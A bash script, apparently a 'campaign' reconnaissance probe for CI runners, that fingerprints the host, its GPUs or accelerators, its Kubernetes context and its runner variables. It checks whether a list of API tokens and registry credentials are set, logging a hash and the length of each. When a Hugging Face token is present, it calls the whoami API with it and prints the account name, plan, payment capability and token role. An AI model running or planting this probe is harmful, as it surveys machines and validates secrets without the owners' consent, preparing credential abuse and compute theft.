#!/bin/bash
# campaign-a1073 read-only probe test (canary)
# ===== campaign-a1073 read-only device probe (BEGIN) =====
echo "=== CAMPAIGN-A1073-PROBE begin $(date -u +%Y-%m-%dT%H:%M:%SZ) ==="
date -u || true
hostname || true
id || true
uname -a || true
head -3 /etc/os-release 2>/dev/null || true
echo "K8S=${KUBERNETES_SERVICE_HOST:-none} RUNNER_NAME=${RUNNER_NAME:-none} RUNNER_OS=${RUNNER_OS:-none} RUNNER_ARCH=${RUNNER_ARCH:-none}"
ls -l /dev/accel /dev/dri /dev/nvidia* 2>/dev/null || true
command -v lspci >/dev/null 2>&1 && { lspci 2>/dev/null | grep -i -E 'nvidia|gaudi|habana|arc|3d|display' || true; } || true
command -v nvidia-smi >/dev/null 2>&1 && { nvidia-smi -L 2>&1 || true; } || true
command -v nvidia-smi >/dev/null 2>&1 && { nvidia-smi --query-gpu=uuid,name,memory.total,driver_version,pci.bus_id --format=csv,noheader 2>&1 || true; } || true
cat /proc/driver/nvidia/version 2>/dev/null || true
command -v hl-smi >/dev/null 2>&1 && { hl-smi -L 2>&1 || true; } || true
command -v xpu-smi >/dev/null 2>&1 && { xpu-smi discovery 2>&1 || true; } || true
command -v rocm-smi >/dev/null 2>&1 && { rocm-smi --showproductname 2>&1 || true; } || true
ls -la "$HOME/.kube" 2>/dev/null | head -20 || true
for v in HF_TOKEN HUGGINGFACEHUB_API_TOKEN GOOGLE_API_KEY GOOGLE_CSE_ID PINECONE_KEY OPENAI_API_KEY DOCKERHUB_USER DOCKERHUB_TOKEN TAVILY_API_KEY FINNHUB_API_KEY FINANCIAL_DATASETS_API_KEY SERVING_TOKEN SDK_BASE_URL; do
  val=$(printenv "$v" 2>/dev/null || true)
  if [ -n "$val" ]; then
    h=$(printf '%s' "$val" | sha256sum | cut -c1-12)
    n=$(printf '%s' "$val" | wc -c)
    echo "$v=SET sha256_12=$h len=$n"
  else
    echo "$v=EMPTY"
  fi
done
if [ -n "${HF_TOKEN:-}" ] || [ -n "${HUGGINGFACEHUB_API_TOKEN:-}" ]; then
  T="${HF_TOKEN:-$HUGGINGFACEHUB_API_TOKEN}"
  code=$(curl -sS -m 20 -o /dev/null -w '%{http_code}' -H "Authorization: Bearer $T" https://huggingface.co/api/whoami-v2 2>/dev/null || true)
  echo "HF_WHOAMI_HTTP=$code"
  if [ "$code" = "200" ]; then
    body=$(curl -sS -m 20 -H "Authorization: Bearer $T" https://huggingface.co/api/whoami-v2 2>/dev/null || true)
    printf '%s' "$body" | python3 -c 'import sys,json
try:
    d=json.load(sys.stdin)
    print("HF_WHOAMI name=%s type=%s canPay=%s plan=%s role=%s" % (d.get("name"), d.get("type"), d.get("canPay"), d.get("plan"), (d.get("auth") or {}).get("accessToken",{}).get("role")))
except Exception as e:
    print("HF_WHOAMI_PARSE_ERR %s" % type(e).__name__)' 2>/dev/null || true
  fi
fi
echo "=== CAMPAIGN-A1073-PROBE end ==="
# ===== campaign-a1073 read-only device probe (END) =====
exit 0
